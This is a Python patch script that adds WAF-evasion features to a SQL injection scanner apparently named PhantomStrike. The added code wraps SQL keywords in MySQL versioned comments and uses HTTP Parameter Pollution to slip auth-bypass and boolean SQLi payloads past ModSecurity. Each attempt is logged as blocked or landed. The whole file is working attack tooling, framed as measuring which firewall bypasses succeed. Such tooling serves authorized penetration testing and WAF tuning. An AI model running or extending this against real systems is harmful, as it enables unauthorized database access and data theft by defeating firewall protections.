#!/usr/bin/env python3
"""
Patch: add advanced evasion techniques to waf_evasion.py (Phase 4.5,
round 2) -- MySQL versioned/inline comments and HTTP Parameter
Pollution (HPP). Both are kept structurally separate from the
existing comment_splitting/case_randomization/whitespace techniques:
build_advanced_variants() is a distinct function (not folded into
build_variants()) and HPP gets its own test path in run(), since it
needs a different request shape (duplicate param name) that _send()
doesn't support. Results tag technique names distinctly
("mysql_versioned_comment", "hpp_decoy_first", "hpp_payload_first")
so a landed/blocked result points at exactly one mechanism, same
discipline as round 1.

Run from PhantomStrike project root:
    python3 patch_add_advanced_evasion.py
"""

path = "phantomstrike/vuln/waf_evasion.py"

with open(path, "r") as f:
    content = f.read()

# --- Patch 1: add mysql_versioned_comment() + build_advanced_variants() ---

old_1 = '''def build_variants(payload: str) -> list:'''

new_1 = '''def mysql_versioned_comment(payload: str) -> str:
    """
    MySQL-specific "version comment" syntax: code inside /*! ... */
    executes normally on MySQL/MariaDB (optionally gated behind a
    version number, e.g. /*!50000OR*/ only runs on server version
    >= 5.00.00 -- omitting the number means "always run"). This is a
    genuinely different comment STYLE than the plain /**/ splitting
    already tested -- worth a separate data point on whether CRS's
    comment-detection rules key on the plain /**/ shape specifically
    or generalize to the /*!...*/ variant too.
    e.g. "1' OR '1'='1" -> "1'/*!50000OR*/'1'='1"
    """
    def repl(match):
        return f"/*!50000{match.group(0)}*/"

    pattern = r"\\b(" + "|".join(_SQLI_KEYWORDS) + r")\\b"
    return re.sub(pattern, repl, payload, flags=re.IGNORECASE)


def build_advanced_variants(payload: str) -> list:
    """
    Second-tier techniques, kept separate from build_variants() above
    since they're a different class of trick (MySQL-dialect-specific
    syntax) rather than generic string obfuscation -- keeping them in
    their own function/result bucket means a "blocked 47/48" summary
    from round 1 isn't silently diluted by round 2's results, and vice
    versa.
    """
    return [
        ("mysql_versioned_comment", mysql_versioned_comment(payload)),
    ]


def build_variants(payload: str) -> list:'''

assert old_1 in content, "PATCH 1 FAILED: build_variants def not found -- aborting, no changes written"
content = content.replace(old_1, new_1)

# --- Patch 2: import build_advanced_variants at usage site ---------------
# (no separate import needed -- same module -- but the run() method needs
# to call it. Patch 3 handles that.)

# --- Patch 3: add _send_hpp() next to _send() ------------------------------

old_3 = '''    def _test_one(self, source: str, technique: str, payload: str) -> dict:'''

new_3 = '''    def _send_hpp(self, param_name: str, decoy_value: str, payload: str, payload_first: bool):
        """
        HTTP Parameter Pollution -- sends param_name TWICE in the same
        request (e.g. id=1&id=' OR 1=1--), rather than obfuscating the
        payload string itself. This is a structural technique, not a
        string one: some WAFs/backends inspect only the FIRST
        occurrence of a repeated param, while PHP's $_GET/$_POST uses
        the LAST occurrence of a duplicate key. If ModSecurity only
        evaluates the first occurrence and PHP executes the second,
        that's a real inspection/execution mismatch -- a different
        bypass class entirely from comment-splitting/case/whitespace.
        payload_first controls the order, since which position "wins"
        is itself an empirical question worth testing both ways rather
        than assuming.
        requests supports a list value for one param key to send it
        multiple times -- params={"id": ["1", payload]} sends
        id=1&id=<payload> in that order.
        """
        headers = {"Cookie": self.session_cookie} if self.session_cookie else None
        values = [payload, decoy_value] if payload_first else [decoy_value, payload]
        params = {self.param_name: values, **self.extra_params}
        try:
            return requests.get(
                self.target_url, params=params, headers=headers,
                timeout=HTTP_REQUEST_TIMEOUT,
            )
        except requests.exceptions.RequestException as e:
            logger.warning(f"HPP request failed for payload {payload[:50]!r}: {e}")
            return None

    def _test_one(self, source: str, technique: str, payload: str) -> dict:'''

assert old_3 in content, "PATCH 3 FAILED: _test_one def not found -- aborting, no changes written"
content = content.replace(old_3, new_3)

# --- Patch 4: wire build_advanced_variants() + HPP into run() -------------

old_4 = '''        for payload in SQLI_AUTH_BYPASS_PAYLOADS:
            self._test_one("auth_bypass", "baseline", payload)
            for technique, variant in build_variants(payload):
                self._test_one("auth_bypass", technique, variant)

        out_path = self._save_results()'''

new_4 = '''        for payload in SQLI_AUTH_BYPASS_PAYLOADS:
            self._test_one("auth_bypass", "baseline", payload)
            for technique, variant in build_variants(payload):
                self._test_one("auth_bypass", technique, variant)

        # Round 2 -- advanced techniques (MySQL versioned comments),
        # same payload sources, kept in the same self.results list but
        # tagged with distinct technique names so they're identifiable
        # in the saved JSON without a second file.
        for true_payload, _false_payload in SQLI_BOOLEAN_PAIRS:
            for technique, variant in build_advanced_variants(true_payload):
                self._test_one("boolean_pair", technique, variant)
        for payload in SQLI_AUTH_BYPASS_PAYLOADS:
            for technique, variant in build_advanced_variants(payload):
                self._test_one("auth_bypass", technique, variant)

        # HTTP Parameter Pollution -- structural technique, tested
        # against the TRUE half of each boolean pair and each
        # auth-bypass payload, both value orders. Decoy value "1" is a
        # simple non-attack baseline for the duplicate slot.
        for true_payload, _false_payload in SQLI_BOOLEAN_PAIRS:
            for payload_first, technique in ((False, "hpp_decoy_first"), (True, "hpp_payload_first")):
                if self.rate_limit_ms > 0:
                    time.sleep(self.rate_limit_ms / 1000.0)
                resp = self._send_hpp(self.param_name, "1", true_payload, payload_first)
                self._record_result("boolean_pair", technique, true_payload, resp)
        for payload in SQLI_AUTH_BYPASS_PAYLOADS:
            for payload_first, technique in ((False, "hpp_decoy_first"), (True, "hpp_payload_first")):
                if self.rate_limit_ms > 0:
                    time.sleep(self.rate_limit_ms / 1000.0)
                resp = self._send_hpp(self.param_name, "1", payload, payload_first)
                self._record_result("auth_bypass", technique, payload, resp)

        out_path = self._save_results()'''

assert old_4 in content, "PATCH 4 FAILED: run() SQLI_AUTH_BYPASS_PAYLOADS block not found -- aborting, no changes written"
content = content.replace(old_4, new_4)

# --- Patch 5: extract shared outcome-recording logic from _test_one() ----
# so HPP results (which don't go through _send()) get the same
# no_response/waf_blocked/backend_error/landed classification without
# duplicating that logic inline above.

old_5 = '''    def _test_one(self, source: str, technique: str, payload: str) -> dict:
        if self.rate_limit_ms > 0:
            time.sleep(self.rate_limit_ms / 1000.0)

        resp = self._send(payload)
        status = resp.status_code if resp is not None else None'''

new_5 = '''    def _record_result(self, source: str, technique: str, payload: str, resp) -> dict:
        """
        Shared outcome-classification logic, extracted so both the
        normal _send() path (_test_one, below) and the HPP path
        (_send_hpp, above) produce identically-shaped, identically-
        classified result dicts instead of duplicating the
        no_response/waf_blocked/backend_error/landed logic twice.
        """
        status = resp.status_code if resp is not None else None

        if status is None:
            outcome = "no_response"
        elif status == 403:
            outcome = "waf_blocked"
        elif status >= 500:
            outcome = "backend_error"
        else:
            outcome = "landed"

        result = {
            "source": source,
            "technique": technique,
            "payload": payload,
            "status_code": status,
            "outcome": outcome,
        }
        self.results.append(result)
        logger.info(f"[{technique}] {outcome.upper()} (HTTP {status}) -- {payload[:60]!r}")
        return result

    def _test_one(self, source: str, technique: str, payload: str) -> dict:
        if self.rate_limit_ms > 0:
            time.sleep(self.rate_limit_ms / 1000.0)

        resp = self._send(payload)
        status = resp.status_code if resp is not None else None'''

assert old_5 in content, "PATCH 5 FAILED: _test_one signature not found -- aborting, no changes written"
content = content.replace(old_5, new_5)

# --- Patch 6: make _test_one() reuse _record_result() instead of duplicating ---

old_6 = '''        if status is None:
            outcome = "no_response"
        elif status == 403:
            outcome = "waf_blocked"
        elif status >= 500:
            outcome = "backend_error"  # WAF passed it through, but not confirmed as a real landed attack
        else:
            outcome = "landed"         # WAF passed it through AND backend responded normally -- the real signal

        result = {
            "source": source,        # "boolean_pair" | "auth_bypass"
            "technique": technique,  # "baseline" | comment_splitting | ...
            "payload": payload,
            "status_code": status,
            "outcome": outcome,
        }
        self.results.append(result)

        logger.info(f"[{technique}] {outcome.upper()} (HTTP {status}) -- {payload[:60]!r}")
        return result'''

new_6 = '''        return self._record_result(source, technique, payload, resp)'''

assert old_6 in content, "PATCH 6 FAILED: inline outcome block in _test_one not found -- aborting, no changes written"
content = content.replace(old_6, new_6)

with open(path, "w") as f:
    f.write(content)

print("Patch applied successfully to", path)
